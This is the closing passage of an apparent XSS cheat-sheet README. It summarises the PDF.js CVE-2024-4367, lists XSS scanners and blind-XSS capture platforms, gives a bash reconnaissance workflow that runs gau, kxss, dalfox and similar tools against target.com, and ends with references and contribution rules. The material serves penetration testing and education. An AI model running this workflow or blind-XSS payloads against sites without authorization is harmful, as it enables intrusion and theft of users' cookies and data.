### CVE-2024-4367 — PDF.js Arbitrary JavaScript Execution

**Affected:** PDF.js < 4.2.67 (used by Firefox and many web apps)  
**Type:** XSS via malicious PDF rendering  
**CVSS:** 7.1 (High)  
**Payload:** Crafted PDF with a malicious font definition that triggered JS execution during rendering.  
**Impact:** Any website embedding PDF.js for document preview was vulnerable. Visiting a malicious PDF triggered script execution in the embedding page's origin.  
**Reference:** https://codeanlabs.com/blog/research/cve-2024-4367-arbitrary-js-execution-in-pdf-js

---

## 🛠️ Tools

| Tool | Purpose | Platform | Link |
|------|---------|----------|------|
| **Burp Suite** | Industry standard web proxy, passive/active XSS scanner, Intruder for payload fuzzing | All | https://portswigger.net/burp |
| **XSStrike** | Intelligent XSS scanner with WAF bypass, DOM analysis, and crawling | Python | https://github.com/s0md3v/XSStrike |
| **dalfox** | Fast XSS scanner with parameter analysis, pipe support, blind XSS | Go | https://github.com/hahwul/dalfox |
| **KNOXSS** | API-based XSS scanner, finds XSS that other scanners miss | SaaS | https://knoxss.me |
| **XSS Hunter** | Blind XSS platform — captures cookies, DOM, screenshots | SaaS | https://xsshunter.trufflesecurity.com |
| **Nuclei** | Template-based scanner with XSS templates | Go | https://github.com/projectdiscovery/nuclei |
| **DalFox** | Parameter analysis + WAF bypass + pipe mode | Go | https://github.com/hahwul/dalfox |
| **kxss** | Find unfiltered XSS reflection points fast | Go | https://github.com/Emoe/kxss |
| **Gxss** | Check for reflected params in URLs | Go | https://github.com/KathanP19/Gxss |
| **freq** | Find interesting parameters in scope for XSS testing | Go | https://github.com/takshal/freq |
| **CSP Evaluator** | Analyze CSP headers for weaknesses | Web | https://csp-evaluator.withgoogle.com |
| **DOMPurify** | Gold standard HTML sanitizer (defense) | JavaScript | https://github.com/cure53/DOMPurify |
| **ezXSS** | Self-hosted blind XSS platform | PHP | https://github.com/ssl/ezXSS |
| **Interactsh** | OOB interaction server for blind XSS | Go | https://github.com/projectdiscovery/interactsh |

### Recon Workflow for XSS

```bash
# Step 1: Find all parameters (using wayback + gau + paramspider)
gau https://target.com | grep "=" | sort -u > params.txt
paramspider -d target.com -o spider.txt

# Step 2: Find reflected parameters quickly
cat params.txt | kxss
cat params.txt | Gxss -c 100 -p Xss

# Step 3: Deep scan with dalfox
cat params.txt | dalfox pipe --silence

# Step 4: Manual testing with Burp Suite
# - Proxy all traffic
# - Use Intruder with XSS payload list
# - Check DOM Invader extension for DOM XSS

# Step 5: Blind XSS payloads in all text fields
# - Contact forms, profile fields, feedback
# - With XSS Hunter payload

# Step 6: Test file uploads for SVG/HTML XSS
# Upload evil.svg, check if served from same origin
```

---

## 📚 References

| Resource | Description | URL |
|----------|-------------|-----|
| **PortSwigger Web Academy** | Free, hands-on XSS labs covering all types | https://portswigger.net/web-security/cross-site-scripting |
| **OWASP XSS Prevention Cheat Sheet** | Defense-focused guide | https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html |
| **OWASP Testing Guide — XSS** | Testing methodology | https://owasp.org/www-project-web-security-testing-guide/ |
| **PayloadsAllTheThings** | Broad payload collection | https://github.com/swisskyrepo/PayloadsAllTheThings |
| **HackTricks XSS** | Comprehensive XSS tricks | https://book.hacktricks.xyz/pentesting-web/xss-cross-site-scripting |
| **XSS Cheat Sheet (PortSwigger)** | Context-aware payload reference | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet |
| **HTML5 Security Cheatsheet** | XSS vectors by HTML5 element | https://html5sec.org |
| **The Tangled Web** | Deep dive into browser security models (book) | https://nostarch.com/tangledweb |
| **The Web Application Hacker's Handbook** | Classic pentest textbook | ISBN: 978-1118026472 |
| **Cure53 DOMPurify Bypasses** | Historical bypass research | https://github.com/cure53/DOMPurify/tree/main/demos |
| **XS-Leaks Wiki** | Advanced cross-site attacks | https://xsleaks.dev |
| **Google's XSS Game** | Practice XSS in a safe environment | https://xss-game.appspot.com |
| **PentesterLab XSS** | Structured XSS learning with certificates | https://pentesterlab.com |

### Papers & Research

- **Klein, A. (2005)** — "DOM Based Cross Site Scripting or XSS of the Third Kind" — the original DOM XSS paper
- **Heiderich et al. (2012)** — "mXSS Attacks: Attacking well-secured Web-Applications by using innerHTML Mutations" — mXSS original research
- **Lekies et al. (2013)** — "25 Million Flows Later: Large-scale Detection of DOM-based XSS" — large scale DOM XSS study
- **Steffens et al. (2019)** — "Don't Trust The Locals: Investigating the Prevalence of Persistent Client-Side Cross-Site Scripting in the Wild"

---

## Contributing

Contributions are welcome and appreciated! Please read [`CONTRIBUTING.md`](CONTRIBUTING.md) before submitting.

**Quick guide:**
- All payloads must be real, tested, and educational
- Include context: what filter it bypasses, what browser it works in
- Format: follow existing markdown style
- No duplicate payloads (check existing content first)
- Security research only — no targeted attack assistance

---

<div align="center">

**If this helped you, please ⭐ star the repo — it helps others find it!**

Made with ❤️ for the security community · [MIT License](LICENSE) · © 2026 Arda Kocadoru

Keywords: `xss cheatsheet` `cross-site scripting` `xss payloads` `filter bypass` `waf bypass` `csp bypass` `dom xss` `blind xss` `xss 2026` `web security` `penetration testing`

</div>
